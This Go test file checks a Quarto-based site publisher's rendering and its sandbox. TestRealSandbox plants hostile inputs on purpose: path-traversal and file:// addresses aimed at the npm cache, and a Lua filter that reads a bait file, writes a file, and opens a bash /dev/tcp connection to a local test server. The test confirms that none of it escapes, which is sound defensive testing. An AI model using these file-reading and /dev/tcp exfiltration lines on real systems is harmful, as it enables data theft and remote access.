package main

import (
	"encoding/base64"
	"maps"
	"net/http"
	"net/http/httptest"
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"slices"
	"strings"
	"testing"
	"time"
)

// realDesign and testDesign are the style files at the top of the repository, besides theme.scss.
var realDesign, testDesign = []string{"_brand.yml", "quarto-look.scss"}, []string{"styles.css"}

// useDesign names the style files of a tested commit in the settings of the shell. The committed settings belong to the
// last released commit (shellCommit), and they change together with it, in the commit that records a release.
func useDesign(shell map[string]any, names []string) {
	known := slices.Concat(realDesign, testDesign)
	files := slices.DeleteFunc(shell["files"].([]any), func(name any) bool { return slices.Contains(known, name.(string)) })
	copies := slices.DeleteFunc(shell["copies"].([]any), func(c any) bool { return slices.Contains(known, c.(map[string]any)["from"].(string)) })
	for _, name := range names {
		files, copies = append(files, name), append(copies, map[string]any{"from": name, "to": "./"})
	}
	shell["files"], shell["copies"] = files, copies
}

// TestRealSite publishes the example report with the real website source, npm and Quarto, to the fake server. With
// SITEPUB_STYLE names another style of the configuration for the scope. With
// SITEPUB_OUT=DIR it leaves the resulting site there for tools/publisher-browser.cjs.
func TestRealSite(t *testing.T) {
	style := os.Getenv("SITEPUB_STYLE")
	quarto, err := exec.LookPath("quarto")
	npm, err2 := exec.LookPath("npm")
	if err != nil || err2 != nil || testing.Short() {
		t.Skip("needs Quarto and npm")
	}
	w := newWorld(t)
	root := must(filepath.Abs("../.."))
	source := strings.TrimSpace(string(must(exec.Command("git", "-C", root, "rev-parse", "HEAD").Output())))
	w.git("fetch", "-q", root, "HEAD")
	w.git("reset", "-q", "--hard", source)
	w.git("push", "-q", "--force", "origin", "HEAD:main")
	w.host["programs"] = map[string]any{"quarto": must(filepath.EvalSymlinks(quarto)), "npm": must(filepath.Abs(npm))}
	w.host["sandbox"].(map[string]any)["read"] = programDirectories()
	w.host["npmCache"] = strings.TrimSpace(string(must(exec.Command(npm, "config", "get", "cache").Output())))
	w.set("repository", "shellCommit", source)
	useDesign(w.config["shell"].(map[string]any), realDesign)
	if style != "" {
		w.config["scopes"].(map[string]any)["mip"].(map[string]any)["style"] = style
	}
	files := w.netlify.deploys[first].Files
	for _, release := range []string{"2026-12-24-interim", "2026-12-24-reading", "2026-12-24-navigation", "2026-12-24-portraits", "2026-12-25-history-library", "2026-12-25-results"} {
		dir := filepath.Join(root, "releases", release)
		check(filepath.WalkDir(dir, func(name string, entry os.DirEntry, err error) error {
			if err == nil && !entry.IsDir() && entry.Name() != ".overlay.json" {
				rel, _ := filepath.Rel(dir, name)
				data := must(os.ReadFile(name))
				files["/"+rel] = fileDigest(data)
				w.netlify.bytes[fileDigest(data)] = data
			}
			return err
		}))
	}
	w.keep(first, goFunctions())
	check(os.RemoveAll(filepath.Join(w.work, "en/labs"))) // only synthetic reports here
	// Publish the new projects pages before reports whose navbar links to /projects.html.
	w.release("--commit", source, "--page", "en/projects.qmd", "--page", "de/projects.qmd")
	report := example("")
	for name, data := range finished() { // one landing page for both formats
		if name != finishedHome {
			report[name] = data
		}
	}
	*report[landingFile] += "- [2026-12-29](reports/2026/12/29/security-stock-isin-xx0000000000/){data-assembly-digest=\"" +
		regexpFind(*report[finishedFile], `(sha256:[0-9a-f]{64})`) + "\"} [2 claims]{.report-info}\n"
	commit := w.commit(report)
	out := w.release("--commit", commit, "--scope", "mip")
	t.Log(out)
	if out := w.expect(0, "New 0, replaced 0", "plan", "--commit", commit, "--scope", "mip"); !strings.Contains(out, "Fingerprint") {
		t.Error("the second render differs")
	}
	page := w.liveFile(mipPrefix + "reports/2026/12/28/index.html")
	for _, part := range []string{`<title>Example report: Alpha &amp; Beta – it's synthetic</title>`, `alt="Two lines: Alpha rises, Beta doesn&#39;t"`,
		`Figure 1: Synthetic index values &amp; no market data`, `stayed at $100 `, `{"claims":[{"id":"analysis-1:clm.alpha","note":"&lt;plain text&gt; {{claim:analysis-1:clm.alpha}}"}]}`,
		`href="../../../../../../results.html"`, homeMark,
		`<p><a href="../../../../">Market Intelligence Pulse</a> <span class="report-badge">Report date 2026-12-28</span> <span class="report-badge">2 claims</span> <span class="report-badge">2 sources</span></p>`,
		`licensed under <a href="https://creativecommons.org/licenses/by/4.0/"`} {
		if !strings.Contains(page, part) {
			t.Errorf("missing in the page: %s", part)
		}
	}
	if strings.Contains(page, "chat") && strings.Contains(page, "chatbot.js") {
		t.Error("the page has the closed chat")
	}
	defer func() { // the site of the example, before the pages below
		if t.Failed() {
			t.Log(w.out.String())
		}
	}()
	if dir := os.Getenv("SITEPUB_OUT"); dir != "" {
		for name := range w.liveFiles() {
			put(filepath.Join(dir, name), w.liveFile(name))
		}
	}

	// Texts with characters that mean something in Markdown, YAML or HTML.
	special := example("security-stock-ticker-xnas-a--b")
	text := special[mipSource+"reports/2026/12/28/security-stock-ticker-xnas-a--b/index.qmd"]
	*text = strings.Replace(*text, `title: "Example report: Alpha & Beta – it's synthetic"`, `title: "A \"B\" <b> *x* {< env HOME >} $5 @c [d](e) #f: -- g\\h"`, 1)
	*text = strings.Replace(*text, "Figure 1: Synthetic index values & no market data", `Figure 1: Costs \*rose\* from \$5 to \$6 \[est.\], a \< b, that is a caption with much more than eighty characters`, 1)
	*text = strings.Replace(*text, `fig-alt="Two lines: Alpha rises, Beta doesn't"`, `fig-alt="A \"quote\", 1 < 2 & it's 5%"`, 1)
	*text += "\n## Überblick & Größe\n\n### Zinsen & Kurse\n\n#### Two years\n\nMail @user, $5 and $6, 1 < 2, a_b_c, x -- y ... \"z\" <https://example.org/?a=1&b=2>\n\n1. One\n2. Two\n\n> Quote\n\n***\n\n`code {x}`\n"
	delete(special, landingFile)
	maps.Copy(report, special)
	*report[landingFile] += "- [Second](reports/2026/12/28/security-stock-ticker-xnas-a--b/){data-assembly-digest=\"" + regexpFind(*text, `(sha256:[0-9a-f]{64})`) + "\"}\n"
	w.release("--commit", w.commit(report), "--scope", "mip")
	page = w.liveFile(mipPrefix + "reports/2026/12/28/security-stock-ticker-xnas-a--b/index.html")
	for _, part := range []string{`&lt;b&gt; *x* {&lt; env HOME &gt;} $5 @c [d](e) #f: -- g\h`, `alt="A &quot;quote&quot;, 1 &lt; 2 &amp; it&#39;s 5%"`,
		`Figure 1: Costs *rose* from $5 to $6 [est.], a &lt; b, that is a caption with much more than eighty characters`, `x -- y ... "z"`, `<code>code {x}</code>`, `<ul class="collapse">`} {
		if !strings.Contains(page, part) {
			t.Errorf("missing in the second page: %s", part)
		}
	}

	// Ordinary pages in both languages, with drawings, image maps and links to other pages.
	before := w.liveFiles()
	// Every page that the program takes as QMD, in one plan: their styles, drawings and shared files pass all rules.
	refused := map[string]string{"en/_discussion-open.qmd": "not a public file", "en/_survey-open.qmd": "not a public file", "en/_survey-2027.qmd": "not a public file", "en/survey.qmd": "metadata",
		"en/events.qmd": "only a part", "de/meet.qmd": "only a part", "en/bibliography.qmd": "only a part", "en/survey-concept.qmd": "metadata",
		"en/survey-presentation.qmd": "a script in an address"} // and without a network, the import of a font stays in its theme
	all := []string{"plan", "--commit", source}
	for _, dir := range []string{"en", "de"} {
		for _, file := range must(filepath.Glob(filepath.Join(w.work, dir, "*.qmd"))) {
			if name := filepath.Base(file); refused["en/"+name]+refused["de/"+name] == "" {
				all = append(all, "--page", dir+"/"+name)
			}
		}
	}
	t.Logf("%d pages: %s", len(all)/2-1, w.expect(0, "Fingerprint", all...))
	w.release("--commit", source, "--page", "en/about.qmd", "--page", "de/timeline.qmd", "--page", "en/index.qmd", "--page", "releases/2026-12-24-portraits/survey-presentation.html", "--page", "en/results.qmd", "--page", "de/results.qmd")
	for _, name := range changed(before, w.liveFiles()) {
		if name != "/about.html" && name != "/de/timeline.html" && name != "/index.html" && name != "/survey-presentation.html" && !strings.HasSuffix(name, "/results.html") && !settings.isShared(name) {
			t.Errorf("%s changed", name)
		}
	}
	for name, reason := range refused {
		w.expect(1, reason, "plan", "--commit", source, "--page", name)
	}
	for name := range w.liveFiles() {
		if html := w.liveFile(name); strings.HasSuffix(name, ".html") && before[name] != w.liveFiles()[name] && regexp.MustCompile(`alpha-auriga\\?\.netlify`).MatchString(html) {
			t.Errorf("%s names the former address", name)
		}
	}
	if !strings.Contains(page, `<meta property="og:image" content="https://alpha-auriga.com/labs/`) {
		t.Error("og:image does not have the public address")
	}

	// The style that the scope does not use stays selectable.
	other := map[string]string{"adapted": "website", "website": "adapted"}[w.config["scopes"].(map[string]any)["mip"].(map[string]any)["style"].(string)]
	used := w.config["scopes"].(map[string]any)["mip"].(map[string]any)["style"]
	w.config["scopes"].(map[string]any)["mip"].(map[string]any)["style"] = other
	fourth := example("security-other-look")
	delete(fourth, landingFile)
	*report[landingFile] += "- [Other](reports/2026/12/28/security-other-look/){data-assembly-digest=\"" + regexpFind(*text, `(sha256:[0-9a-f]{64})`) + "\"}\n"
	maps.Copy(report, fourth)
	w.release("--commit", w.commit(report), "--scope", "mip")
	if !strings.Contains(w.liveFile(mipPrefix+"reports/2026/12/28/security-other-look/index.html"), "/report-"+other+".css") {
		t.Errorf("the report does not have the style %s", other)
	}
	w.config["scopes"].(map[string]any)["mip"].(map[string]any)["style"] = used

	// Another look is a matter of the configuration: here a style sheet that no release knows.
	look := w.config["styles"].(map[string]any)[w.config["scopes"].(map[string]any)["mip"].(map[string]any)["style"].(string)].(map[string]any)
	options := look["options"].([]any)
	for i, line := range options {
		if strings.HasPrefix(line.(string), "css: ") {
			options[i] = "css: /report-look.css"
		}
	}
	look["files"] = []any{"styles/report-look.css"}
	put(w.file("styles/report-look.css"), ".claim-card { border: 1px solid }")
	third := example("security-look")
	delete(third, landingFile)
	*report[landingFile] += "- [Third](reports/2026/12/28/security-look/){data-assembly-digest=\"" + regexpFind(*text, `(sha256:[0-9a-f]{64})`) + "\"}\n"
	maps.Copy(report, third)
	w.release("--commit", w.commit(report), "--scope", "mip")
	sheet := regexpFind(w.liveFile(mipPrefix+"reports/2026/12/28/security-look/index.html"), `href="(/shared/[^"]+/report-look\.css)"`)
	if !strings.Contains(w.liveFile(sheet), ".claim-card") {
		t.Error("the style sheet of the scope is missing")
	}
}

// programDirectories is what Quarto and node need on this kind of computer. The host file of the real run names the same.
func programDirectories() []any {
	list := []any{"/usr/lib", "/usr/bin", "/usr/share", "/bin", "/System"}
	for _, name := range []string{"quarto", "node"} {
		list = append(list, filepath.Dir(filepath.Dir(must(filepath.EvalSymlinks(must(exec.LookPath(name)))))))
	}
	for _, dir := range []string{"/opt/homebrew/bin", "/opt/homebrew/lib", "/opt/homebrew/opt", "/opt/homebrew/Cellar", "/opt/homebrew/etc/openssl@4"} {
		if _, err := os.Stat(dir); err == nil {
			list = append(list, dir)
		}
	}
	return list
}

// TestRealSandbox starts hostile metadata and a hostile filter on purpose, past the check of the source.
func TestRealSandbox(t *testing.T) {
	quarto, err := exec.LookPath("quarto")
	npm, err2 := exec.LookPath("npm")
	if err != nil || err2 != nil || testing.Short() {
		t.Skip("needs Quarto and npm")
	}
	w := newWorld(t)
	root := must(filepath.Abs("../.."))
	source := strings.TrimSpace(string(must(exec.Command("git", "-C", root, "rev-parse", "HEAD").Output())))
	w.git("fetch", "-q", root, "HEAD")
	w.git("reset", "-q", "--hard", source)
	useDesign(w.config["shell"].(map[string]any), realDesign)
	w.host["programs"] = map[string]any{"quarto": must(filepath.EvalSymlinks(quarto)), "npm": npm}
	w.host["sandbox"].(map[string]any)["read"] = programDirectories()
	w.host["npmCache"] = strings.TrimSpace(string(must(exec.Command(npm, "config", "get", "cache").Output())))
	hits := 0
	server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) { hits++ }))
	defer server.Close()
	bait := filepath.Join(w.dir, "bait.html")
	put(bait, "<!-- BAITTEXT -->")
	s := must(newSite(must(loadWorld(w)), time.Unix(1, 0)))
	defer s.close()
	check(s.prepare((&app{config: s.config}).repository(), source))
	render := func(data string) (string, error) {
		p := &page{source: "en/about.qmd", output: "/about.html", data: []byte(data)}
		err := s.render([]*page{p}, nil)
		defer func() {
			if p.copy != nil {
				p.copy.close()
			}
		}()
		return p.html, err
	}
	if html, err := render("---\ntitle: \"x\"\n---\n\nText\n"); err != nil || !strings.Contains(html, "Text") {
		t.Fatal(err)
	}
	if html, err := render("---\ntitle: \"x\"\ninclude-in-header:\n  - file: " + bait + "\n---\n\nText\n"); strings.Contains(html, "BAITTEXT") {
		t.Errorf("a page read a file: %v", err)
	} else {
		t.Logf("include: %v", err)
	}
	// N-05: a page with embedded resources and a file in the cache of npm. Its place was only open for npm.
	cache := filepath.Join(w.dir, "npm")
	put(filepath.Join(cache, "_logs/bait.txt"), "BAITTEXT")
	s.config.host.NpmCache = cache
	for _, address := range []string{"file://" + cache + "/_logs/bait.txt", strings.Repeat("../", 20) + cache[1:] + "/_logs/bait.txt"} {
		html, err := render("---\ntitle: \"x\"\nformat:\n  revealjs:\n    standalone: true\n    embed-resources: true\n---\n\n## A\n\n<img src=\"" + address + "\">\n")
		if strings.Contains(html, "BAITTEXT") || strings.Contains(html, base64.StdEncoding.EncodeToString([]byte("BAITTEXT"))[:9]) || strings.Contains(html, "data:text/plain") {
			t.Errorf("a page embeds a file of the cache: %s", address)
		}
		if err == nil && s.config.checkLinks(html, "/about.html", inventory{Files: map[string]string{"/about.html": "1"}}, true) == nil {
			t.Errorf("a page with an address of this computer passes: %s", address)
		}
		t.Logf("embed %s: %v", address, err)
	}
	put(filepath.Join(s.dir, "en/evil.lua"), `function Pandoc(d)
  local f = io.open("`+bait+`"); local a = f and f:read("a") or "NOFILE"
  local w = io.open("`+w.dir+`/written", "w")
  local p = io.popen("cat `+bait+` 2>&1; /bin/bash -c 'exec 3<>/dev/tcp/`+strings.Replace(strings.TrimPrefix(server.URL, "http://"), ":", "/", 1)+` && echo GET / >&3'"); local b = p and p:read("a") or "NOSHELL"
  pcall(pandoc.mediabag.fetch, "`+server.URL+`/x")
  table.insert(d.blocks, pandoc.Para("FILTER RAN " .. a .. " " .. tostring(w) .. " " .. (b:find("BAITTEXT") and "LEAK" or "nothing")))
  return d
end`)
	html, err := render("---\ntitle: \"x\"\nfilters: [evil.lua]\n---\n\nText\n")
	if err != nil || !strings.Contains(html, "FILTER RAN NOFILE nil nothing") {
		t.Errorf("the filter did not run, or it got something: %v", err)
	}
	if _, err := os.Stat(filepath.Join(w.dir, "written")); err == nil || hits != 0 {
		t.Errorf("a file or a request left the sandbox: %d requests", hits)
	}
}
